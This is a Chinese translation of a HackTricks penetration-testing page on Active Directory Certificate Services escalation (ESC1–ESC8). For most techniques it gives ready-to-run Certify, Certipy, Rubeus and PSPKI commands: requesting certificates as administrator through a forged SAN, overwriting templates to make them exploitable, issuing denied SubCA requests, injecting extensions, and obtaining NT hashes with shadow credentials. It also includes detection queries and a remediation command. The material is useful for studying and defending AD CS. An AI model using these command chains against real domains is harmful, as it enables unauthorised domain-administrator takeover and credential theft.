# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>AD CS 域提权

{{#include ../../../banners/hacktricks-training.md}}


**以下是相关文章中提权技术部分的摘要：**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>配置错误的证书模板 - ESC1

### <span class="translation-source-anchor" id="explanation"></span>说明

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>配置错误的证书模板 - ESC1 详解

- **企业 CA 向低权限用户授予了注册权限。**
- **无需经理审批。**
- **无需授权人员签名。**
- **证书模板上的安全描述符权限过于宽松，允许低权限用户获得注册权限。**
- **证书模板配置了便于身份验证的扩展密钥用法（EKU）：**
  - 其中包含客户端身份验证（OID 1.3.6.1.5.5.7.3.2）、PKINIT 客户端身份验证（1.3.6.1.5.2.3.4）、智能卡登录（OID 1.3.6.1.4.1.311.20.2.2）、任意用途（OID 2.5.29.37.0）等扩展密钥用法（EKU）标识符，或者不设置 EKU（SubCA）。
- **模板允许请求者在证书签名请求（CSR）中加入 subjectAltName：**
  - 如果证书中存在 subjectAltName (SAN)，Active Directory (AD) 会优先使用它进行身份验证。这意味着，只要在 CSR 中指定 SAN，就可以申请证书来冒充任意用户（例如域管理员）。请求者能否指定 SAN，由证书模板的 AD 对象中的 `mspki-certificate-name-flag` 属性指示。此属性是一个位掩码；如果其中包含 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` 标志，请求者便可以指定 SAN。

> [!CAUTION]
> 这些设置表明该模板可能属于 ESC1，但并不能证明冒充路径已经打通。请确认目标主体能够在发布该模板的 CA 上注册、CA 允许注册，并且签发的证书符合身份验证端点的强 SID 映射规则。在当前已修补的 KDC 上，如果证书的 SID 与目标不匹配，KDC 可能会拒绝请求的 UPN；另请参阅[Microsoft 的证书映射指南](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)。

授予**域计算机**的注册权限，可能会使预先创建的计算机身份具备注册资格，即使原始用户无权注册也是如此。应单独评估计算机主体的权限。发起请求前，请检查 `msPKI-Minimal-Key-Size`：如果模板要求使用 4096 位 RSA 密钥，就会拒绝客户端默认的 2048 位密钥。只有在 CA 和 KDC 接受由此产生的证书及其映射时，请求中提供的目标 SID 才能解决 SID 不匹配问题；仅凭模板标志或 Enroll ACE 都不足以证明这一点。

有时启用此功能是为了支持产品或部署服务即时生成 HTTPS 证书或主机证书，也可能是因为对相关机制缺乏了解。

需要指出的是，使用此选项创建证书会触发警告；而复制现有证书模板（例如 `WebServer` 模板， 该模板启用了 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`），然后修改它以加入身份验证 OID，则不会触发警告。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>滥用

要**查找存在漏洞的证书模板**，可以运行：

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

要**利用此漏洞冒充管理员**，可以运行：

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

然后，可以将生成的**证书转换为 `.pfx`** 格式，并再次使用 Rubeus 或 certipy 进行**身份验证**：<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

可以使用 Windows 二进制程序“Certreq.exe”和“Certutil.exe”生成 PFX：https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

可以通过运行以下 LDAP 查询，枚举 AD 林配置架构中的证书模板，具体而言，是那些无需审批或签名、具有客户端身份验证或智能卡登录 EKU， 并启用了 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` 标志的模板：

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>配置错误的证书模板 - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>说明

第二种滥用场景是第一种场景的变体：

1. 企业 CA 授予低权限用户证书注册权限。
2. 已禁用经理审批要求。
3. 未要求授权签名。
4. 证书模板上过于宽松的安全描述符向低权限用户授予了证书注册权限。
5. **证书模板被设置为包含“任意用途”EKU，或不包含 EKU。**

**“任意用途”EKU**允许攻击者获取可用于**任何目的**的证书，包括客户端身份验证、服务器身份验证、代码签名等。可以采用**用于 ESC3 的相同技术**来利用此场景。

**不含 EKU**的证书可充当从属 CA 证书，可被用于**任何目的**，并且**还可用于签署新证书**。因此，攻击者可以利用从属 CA 证书，在新证书中指定任意 EKU 或字段。

不过，如果从属 CA 未受 **`NTAuthCertificates`** 对象信任（这是默认设置），则为**域身份验证**创建的新证书将无法使用。尽管如此，攻击者仍可创建**包含任意 EKU**且证书值任意的新证书。这些证书可能会被广泛**滥用**（例如用于代码签名、服务器身份验证等），并可能对网络中的其他应用造成重大影响，例如 SAML、AD FS 或 IPSec。<sup>[[6]](#references)</sup>

要枚举 AD 林配置架构中符合此场景的模板，可以运行以下 LDAP 查询：

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>配置错误的注册代理模板 - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>说明

此场景与第一种和第二种类似，但**滥用**了**不同的 EKU**（证书请求代理）和**两个不同的模板**（因此有两组要求），

**证书请求代理 EKU**（OID 1.3.6.1.4.1.311.20.2.1）在 Microsoft 文档中称为**注册代理**，它允许主体代表**其他用户** **申请** **证书**。

**“注册代理”** 在此类**模板**中申请证书，并使用由此获得的**证书代表其他用户为 CSR 联合签名**。随后，它将**联合签名的 CSR** **发送**给 CA，并在**模板**中申请，该模板**允许“代表他人申请”**， CA 随后会返回一张属于 **“其他”用户的证书**。<sup>[[6]](#references)</sup>

**要求 1：**

- 企业 CA 向低权限用户授予了申请权限。
- 未要求经理审批。
- 不要求授权签名。
- 证书模板的安全描述符过于宽松，向低权限用户授予了申请权限。
- 证书模板包含证书请求代理 EKU，因此可以代表其他主体申请其他证书模板。

**要求 2：**

- 企业 CA 向低权限用户授予了申请权限。
- 绕过了经理审批。
- 版本 1 的目标模板可能允许注册代理申请，而无需较新的细粒度签发策略控制；对于版本 2 或更高版本，应评估其应用策略签发要求和授权签名，而不能仅凭版本排除该模板。
- 证书模板中定义的 EKU 允许进行域身份验证。
- CA 未应用注册代理限制。

目标模板还必须由所选 CA 发布、允许目标帐户申请，并支持预期的域身份验证用途。请检查该帐户所需的主题/SAN 属性；例如，如果模板从 AD 获取主题电子邮件地址，则对于缺少必需 `mail` 值的帐户，该模板无法签发证书。仅有代理证书并不能满足这些目标模板条件。

### <span class="translation-source-anchor" id="abuse-1"></span>滥用

你可以使用 [**Certify**](https://github.com/GhostPack/Certify) 或 [**Certipy**](https://github.com/ly4k/Certipy) 来滥用此场景：<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

企业 CA 可以限制允许**获取** **注册代理证书**的**用户**、允许注册**代理**申请的模板，以及注册代理可以代表其行事的**帐户**。这可以通过打开 `certsrc.msc` **管理单元**、**右键单击 CA**、**单击“属性”**，然后**导航**到“Enrollment Agents”选项卡来实现。

不过，值得注意的是，CA 的**默认**设置为“**不限制注册代理**”。即使管理员启用了对注册代理的限制，并将其设置为“限制注册代理”，默认配置仍然极其宽松。它允许**所有人**以任意身份访问并注册所有模板。

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>使用 Certi-Bhai 编写的仅适用于 Windows 的 PowerShell PoC

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai)无需 Certify 或 Certipy，即可演练 ESC1 和 ESC2/ESC3。其脚本使用 `X509Enrollment` COM API 创建可导出的 2048 位 RSA 密钥，构建 PKCS#10 请求，通过 LDAP 查找第一个 `pKIEnrollmentService`，再通过 `CertificateAuthority.Request` 提交请求， 将响应安装到 `Cert:\CurrentUser\My`，并导出 Base64 编码的 PFX。ESC1 脚本会添加攻击者选择的 UPN SAN（`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`，值为 `0xb`），而 ESC2/ESC3 脚本则使用第一个证书为代理申请签署 PKCS#7 请求。<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

脚本会打印包含私钥的 **PFX** 的 Base64 编码，以便直接用于 Rubeus。不要将其替换为 `[Convert]::ToBase64String($cert.RawData)`：`RawData`仅对公有证书进行编码，无法为 PKINIT 请求签名。<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>易受攻击的证书模板访问控制 - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**说明**

**安全描述符**定义了特定 **AD 主体**对**证书模板**拥有的**权限**。

如果**攻击者**拥有足够的**权限**来**修改** **模板**，并**实施**以下任意**可利用的错误配置**：**前文**所述的权限提升便有可能实现。

证书模板的常见权限包括：<sup>[[6]](#references)</sup>

- **所有者：** 对对象拥有隐式控制权，可以修改任何属性。
- **完全控制：** 对对象拥有完全权限，包括修改任何属性的能力。
- **写入所有者：** 允许将对象的所有者更改为攻击者控制的主体。
- **写入 DACL：** 允许调整访问控制列表，从而可能授予攻击者完全控制权。
- **写入属性：** 允许编辑对象的任何属性。

还应检查 `CN=Certificate Templates,CN=Public Key Services,CN=Services,...` 容器上的 DACL。适用于 [`pKICertificateTemplate` 类](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c)的 `CreateChild` ACE，或范围较广的完全控制权限， 可用于创建新的模板对象。[Microsoft 文档](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44)说明该容器存放这些模板对象。在判断创建操作是否有效之前，请检查匹配的拒绝 ACE 和继承设置。创建模板本身并不会签发证书：CA 必须发布该模板，请求主体必须具有注册权限，并且证书必须在身份验证端点映射到预期身份。

### <span class="translation-source-anchor" id="abuse-2"></span>滥用

要找出对模板及其他 PKI 对象具有编辑权限的主体，请使用 Certify 枚举：

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

以下是一个与前例类似的提权示例：

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 指用户对证书模板具有写入权限。例如，可以滥用此权限覆盖证书模板的配置，使模板易受 ESC1 攻击。

即使某模板允许注册者提供主题，但其用途仅为服务器身份验证，它本身也不是用户登录模板。如果拥有有效的模板控制权限，攻击者便可在请求证书之前更改其身份验证 EKU 或应用程序策略；[Microsoft 说明了智能卡登录 EKU 的登录用途](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts)。请确认 CA 已发布修改后的模板、请求者可以注册、审批/签名要求均已满足，并且签发的证书映射到预期账户。尤其是，[处于完全强制模式的已修补域控制器](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)会拒绝缺少强映射的证书；在请求中添加目标 UPN 并不能绕过该要求。

如上面的路径所示，只有 `JOHNPC` 拥有这些权限，但我们的用户 `JOHN` 新增了一条指向 `JOHNPC` 的 `AddKeyCredentialLink` 边。由于此技术与证书有关，我也实现了这种攻击， 它被称为 [影子凭据](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab)。<sup>[[8]](#references)</sup>下面简单介绍一下 Certipy 的 `shadow auto` 命令，它可用于获取受害者的 NT 哈希。

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** 可以通过一条命令覆盖证书模板的配置。**默认情况下**，Certipy 会**覆盖**配置，使其**易受 ESC1 攻击**。我们还可以指定 **`-save-old` 参数来保存旧配置**，这有助于在攻击后**恢复**配置。

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>易受攻击的 PKI 对象访问控制 - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>说明

基于 ACL 的关系网络错综复杂，其中涉及多个证书模板和证书颁发机构之外的对象，这可能影响整个 AD CS 系统的安全性。这些会显著影响安全性的对象包括：

- CA 服务器的 AD 计算机对象，它可能通过 S4U2Self 或 S4U2Proxy 等机制遭到攻陷。
- CA 服务器的 RPC/DCOM 服务器。
- 特定容器路径 `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>` 中的任何 AD 后代对象或容器。该路径包括但不限于证书模板容器、证书颁发机构容器、NTAuthCertificates 对象以及注册服务容器等容器和对象。

如果低权限攻击者设法控制这些关键组件中的任何一个，PKI 系统的安全性就可能受到威胁。<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>说明

[**CQure Academy 的帖子**](https://cqureacademy.com/blog/enhanced-key-usage)中讨论的主题也涉及 **`EDITF_ATTRIBUTESUBJECTALTNAME2`** 标志的影响，正如 Microsoft 所述。在证书颁发机构（CA）上启用此配置后，便允许在**主题备用名称**中加入**用户定义的值**，适用于**任何请求**，包括基于 Active Directory® 构建的请求。因此，**入侵者**可以通过为域**身份验证**配置的**任意模板**申请证书，尤其是允许**非特权**用户申请的模板，例如标准的“用户”模板。这样一来，入侵者便能获取证书，从而以域管理员或域内**任何其他活动实体**的身份进行身份验证。<sup>[[9]](#references)</sup>

**注意**：通过 `-attrib "SAN:"` 参数在 `certreq.exe` 中将**备用名称**添加到证书签名请求（CSR）的方法（称为“名称-值对”），与 ESC1 中利用 SAN 的策略有所**不同**。区别在于**账户信息的封装方式**——信息存储在证书属性中，而非扩展中。

### <span class="translation-source-anchor" id="abuse-3"></span>滥用

组织可以使用以下 `certutil.exe` 命令检查此设置是否已启用：

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

此操作本质上使用了**远程注册表访问**，因此也可以采用以下替代方法：

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

[**Certify**](https://github.com/GhostPack/Certify) 和 [**Certipy**](https://github.com/ly4k/Certipy) 等工具能够检测此错误配置并加以利用：<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

如果拥有**域管理员**权限或同等权限，可以在任意工作站执行以下命令来更改这些设置：

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

若要在环境中禁用此配置，可以使用以下命令移除此标志：

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> 在 2022 年 5 月安全更新发布后，新颁发的**证书**将包含一个**安全扩展**，其中加入了**请求者的 `objectSid` 属性**。对于 ESC1，此 SID 来源于指定的 SAN。而对于 **ESC6**，SID 与**请求者的 `objectSid`** 一致，而非 SAN。\
> 要利用 ESC6，系统必须容易受到 ESC10（弱证书映射）的攻击；ESC10 会优先采用 **SAN，而非新的安全扩展**。

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>易受攻击的证书颁发机构访问控制 - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>攻击 1

#### <span class="translation-source-anchor" id="explanation-6"></span>说明

证书颁发机构的访问控制通过一组权限实现，这些权限用于管理 CA 的操作。可以通过打开 `certsrv.msc`，右键单击 CA 并选择“属性”，然后转到“安全”选项卡来查看这些权限。此外，也可以使用 PSPKI 模块通过以下命令枚举权限：

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

这可以深入了解主要权限，即 **`ManageCA`** 和 **`ManageCertificates`**，它们分别对应“CA 管理员”和“证书管理器”角色。<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>滥用

在证书颁发机构上拥有 **`ManageCA`** 权限，使主体能够使用 PSPKI 远程修改设置。这包括切换 **`EDITF_ATTRIBUTESUBJECTALTNAME2`** 标志，从而允许在任何模板中指定 SAN，这是提升域权限的关键环节。

借助 PSPKI 的 **Enable-PolicyModuleFlag** cmdlet，可以简化这一过程，无需直接与图形界面交互即可完成修改。

拥有 **`ManageCertificates`** 权限即可批准待处理请求，从而有效绕过“CA 证书管理器审批”这一安全措施。

可以结合使用 **Certify** 和 **PSPKI** 模块来请求、批准和下载证书：

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>攻击 2

#### <span class="translation-source-anchor" id="explanation-7"></span>说明

> [!WARNING]
> 在**上一次攻击**中，使用 **`Manage CA`** 权限**启用**了 **EDITF_ATTRIBUTESUBJECTALTNAME2** 标志，以实施 **ESC6 攻击**， 但必须重启 CA 服务（`CertSvc`）后才会生效。拥有 `Manage CA` 访问权限的用户也可以**重启服务**。但是，这**并不意味着用户可以远程重启服务**。此外，由于 2022 年 5 月的安全更新，在大多数已安装补丁的环境中，E**SC6 可能无法直接生效**。

因此，这里介绍另一种攻击。

Perquisites:

- 仅需 **`ManageCA` 权限**
- **`Manage Certificates`** 权限（可通过 **`ManageCA`** 授予）
- 证书模板 **`SubCA`** 必须处于**启用**状态（可通过 **`ManageCA`** 启用）

此技术利用了这样一个事实：拥有 `Manage CA` _和_ `Manage Certificates` 访问权限的用户可以**签发原本失败的证书请求**。**`SubCA`** 证书模板**容易受到 ESC1 攻击**，但**只有管理员**才能在该模板中注册。因此，**用户**可以**请求**在 **`SubCA`** 中注册——该请求会被**拒绝**——但 **随后由管理器签发**。<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>滥用

你可以通过将自己的用户帐户添加为新的主管，**为自己授予 `Manage Certificates`** 访问权限。

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

使用 `-enable-template` 参数可以在 CA 上**启用** **`SubCA`** 模板。默认情况下，`SubCA` 模板处于启用状态。

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

如果我们已满足执行此攻击的前提条件，就可以先**申请基于 `SubCA` 模板的证书**。

**此申请将被拒绝**，但我们会保存私钥并记下申请 ID。

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

凭借我们的 **`Manage CA` 和 `Manage Certificates`** 权限，我们接着可以使用 `ca` 命令和 `-issue-request <request ID>` 参数，**签发这份被拒绝的证书**申请。

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

最后，我们可以使用 `req` 命令和 `-retrieve <request ID>` 参数，**获取已签发的证书**。

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>攻击 3 – 滥用 Manage Certificates 扩展（SetExtension）

#### <span class="translation-source-anchor" id="explanation-8"></span>说明

除了经典的 ESC7 滥用方式（启用 EDITF 属性或批准待处理的申请）之外，**Certify 2.0** 还揭示了一种全新的原语，只需在企业 CA 上拥有 *Manage Certificates*（又称 **Certificate Manager / Officer**）角色即可。<sup>[[3]](#references)</sup>

任何拥有 *Manage Certificates* 权限的主体都可以调用 `ICertAdmin::SetExtension` RPC 方法。虽然过去合法 CA 通常使用此方法更新**待处理**申请上的扩展， 但攻击者可以滥用它，向正在等待审批的申请**追加*非默认*证书扩展**（例如自定义的 *Certificate Issuance Policy* OID，如 `1.1.1.1`）。

由于目标模板**未为该扩展定义默认值**，因此申请最终获批签发时，CA 不会覆盖攻击者控制的值。由此生成的证书便包含攻击者指定的扩展，可用于：

* 满足其他易受攻击模板的应用程序 / 签发策略要求（从而提升权限）。
* 注入额外的 EKU 或策略，使证书在第三方系统中获得意料之外的信任。

简而言之，*Manage Certificates*——过去被认为是 ESC7 中“权限较弱”的一部分——如今也可用于全面提升权限或长期维持持久访问，而且无需修改 CA 配置，也不需要权限要求更严格的 *Manage CA* 权限。

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>使用 Certify 2.0 滥用此原语

1. **提交一份将保持*待处理*状态的证书申请。** 可以使用需要管理员审批的模板来确保这一点：
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. 使用新的 `manage-ca` 命令，**向待处理的申请追加自定义扩展**：
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *如果模板尚未定义 *Certificate Issuance Policies* 扩展，那么签发后，上述值将会保留。*

3. **签发该申请**（如果你的角色还拥有 *Manage Certificates* 审批权限），或者等待操作员批准。签发后，下载证书：
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. 生成的证书现在包含恶意签发策略 OID，可用于后续攻击（例如 ESC13、域权限提升等）。

> 注意：也可以通过 `ca` 命令和 `-set-extension` 参数，使用 Certipy ≥ 4.7 执行相同攻击。

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>将 NTLM 中继到 AD CS HTTP 终结点 – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>说明

> [!TIP]
> 在**安装了 AD CS**的环境中，如果存在**易受攻击的 Web 注册终结点**，并且至少发布了一个允许**域计算机注册和客户端身份验证**的**证书模板**（例如默认的 **`Machine`** 模板）， 那么**任何启用了后台打印程序服务的计算机都可能遭到攻击者入侵**!

AD CS 支持多种**基于 HTTP 的注册方法**，管理员可通过安装额外的服务器角色来启用这些方法。这些基于 HTTP 的证书注册接口容易受到**NTLM 中继攻击**。攻击者可以从一台**已遭入侵的计算机发起攻击，冒充任何通过入站 NTLM 进行身份验证的 AD 帐户**。攻击者冒充受害者帐户后，可以访问这些 Web 接口，**使用 `User` 或 `Machine` 证书模板申请客户端身份验证证书**。

- **Web 注册接口**（较旧的 ASP 应用，位于 `http://<caserver>/certsrv/`）默认仅使用 HTTP，因此无法防御 NTLM 中继攻击。此外，该接口通过其 HTTP Authorization 标头明确只允许 NTLM 身份验证，因此无法使用 Kerberos 等更安全的身份验证方法。
- **证书注册服务**（CES）、**证书注册策略**（CEP）Web 服务和**网络设备注册服务**（NDES）默认通过其 HTTP Authorization 标头支持协商身份验证。协商身份验证**同时支持** Kerberos 和 **NTLM**，攻击者可在中继攻击期间**降级为 NTLM**身份验证。尽管这些 Web 服务默认启用 HTTPS，但仅使用 HTTPS **并不能防御 NTLM 中继攻击**。只有将 HTTPS 与通道绑定结合使用，才能保护 HTTPS 服务免受 NTLM 中继攻击。遗憾的是，AD CS 不会在 IIS 上启用身份验证扩展保护，而这是通道绑定所必需的。<sup>[[6]](#references)</sup>

NTLM 中继攻击的一个常见**问题**是**NTLM 会话持续时间很短**，而且攻击者无法与**要求 NTLM 签名**的服务交互。

然而，利用 NTLM 中继攻击为用户获取证书即可克服这一限制，因为会话持续时间由证书的有效期决定，而且该证书可用于**要求 NTLM 签名**的服务。有关如何使用窃取的证书，请参阅：


{{#ref}}
account-persistence.md
{{#endref}}

NTLM 中继攻击的另一个限制是，**受害者帐户必须向攻击者控制的计算机进行身份验证**。攻击者可以等待，也可以尝试**强制**进行此身份验证：


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**滥用**

[**Certify**](https://github.com/GhostPack/Certify) 的 `cas` 可枚举**已启用的 HTTP AD CS 终结点**：<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

企业证书颁发机构（CA）使用 `msPKI-Enrollment-Servers` 属性存储证书注册服务（CES）终结点。可以使用工具 **Certutil.exe** 解析并列出这些终结点：

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

